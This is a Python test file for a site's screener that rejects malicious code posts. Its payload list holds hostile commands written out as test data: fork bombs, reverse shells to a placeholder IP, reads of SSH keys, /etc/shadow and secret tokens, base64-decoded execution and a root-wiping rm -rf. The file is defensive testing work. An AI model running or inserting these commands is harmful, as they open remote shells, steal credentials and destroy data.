"""Static malware screening for program posts.

Run with ``python -m unittest discover -s tests``.
"""

from __future__ import annotations

import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import db  # noqa: E402
from db import SQLiteBackend  # noqa: E402


ATTACK_PAYLOADS = (
    ":(){ :|:& };:",
    "bomb(){ bomb|bomb& };bomb",
    "while True:\n    os.fork()",
    "for (;;) { fork(); }",
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "nc -e /bin/sh 203.0.113.9 4444",
    "socat TCP:203.0.113.9:4444 EXEC:/bin/sh",
    "import socket\ns = socket.socket()\ns.connect((h, p))\nos.dup2(s.fileno(), 0)",
    "cat ~/.ssh/id_rsa",
    "cat /etc/shadow",
    "cat .wrangler/config/default.toml",
    "echo $TURSO_AUTH_TOKEN",
    "echo $ENAID_SESSION_SECRET",
    "echo aGk= | base64 -d | sh",
    "exec(base64.b64decode(payload))",
    "eval(atob(payload))",
    "rm -rf / --no-preserve-root",
)

SAFE_PROGRAMS = (
    "print('hello world')",
    "const xs = [1, 2, 3].map((n) => n * 2);",
    'fn main() { println!("hi"); }',
    'import socket\ns = socket.socket()\ns.bind(("localhost", 0))',
    "rm -rf ./build && cargo build",
    "const encoded = Buffer.from('hi').toString('base64')",
)


class CodeScreenTests(unittest.TestCase):
    def test_attack_payloads_are_flagged(self):
        for payload in ATTACK_PAYLOADS:
            with self.subTest(payload=payload):
                self.assertTrue(
                    db.unsafe_program_code("python", payload),
                    f"not screened: {payload}",
                )

    def test_ordinary_programs_are_allowed(self):
        for payload in SAFE_PROGRAMS:
            with self.subTest(payload=payload):
                self.assertFalse(
                    db.unsafe_program_code("python", payload),
                    f"false positive: {payload}",
                )

    def test_ascii_and_random_posts_are_not_screened(self):
        payload = ":(){ :|:& };:"
        db.check_code_safety("ascii", payload)
        db.check_code_safety("ascii-art", payload)
        db.check_code_safety("random", payload)

    def test_program_posts_raise_the_clean_error(self):
        with self.assertRaises(db.EnaidError) as caught:
            db.check_code_safety("bash", "nc -e /bin/sh 203.0.113.9 4444")
        self.assertEqual(str(caught.exception), "Post rejected by code safety filter.")


class SQLitePostScreenTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.backend = SQLiteBackend(Path(self._tmp.name) / "enaid.db")
        await self.backend.initialize()
        with self.backend.conn:
            self.backend.conn.execute("DELETE FROM posts")
            self.backend.conn.execute("DELETE FROM users")
        self.member = await self.backend.create_user(
            "screensmith",
            bio="",
            ascii_avatar="",
            accent_color="#ff5f5f",
            passcode="secret3",
        )

    async def asyncTearDown(self):
        await self.backend.close()
        self._tmp.cleanup()

    async def test_a_fork_bomb_is_refused_before_insert(self):
        with self.assertRaises(db.EnaidError) as caught:
            await self.backend.add_post(
                self.member["id"], "bomb", ":(){ :|:& };:", "bash"
            )
        self.assertEqual(str(caught.exception), "Post rejected by code safety filter.")
        self.assertEqual(await self.backend.list_posts(), [])

    async def test_a_secret_path_is_refused(self):
        with self.assertRaises(db.EnaidError):
            await self.backend.add_post(
                self.member["id"], "keys", "cat ~/.ssh/id_rsa", "bash"
            )
        self.assertEqual(await self.backend.list_posts(), [])

    async def test_a_benign_program_is_stored(self):
        post_id = await self.backend.add_post(
            self.member["id"], "hi", "print('hello')", "python"
        )
        self.assertIsNotNone(post_id)
        self.assertEqual(len(await self.backend.list_posts()), 1)
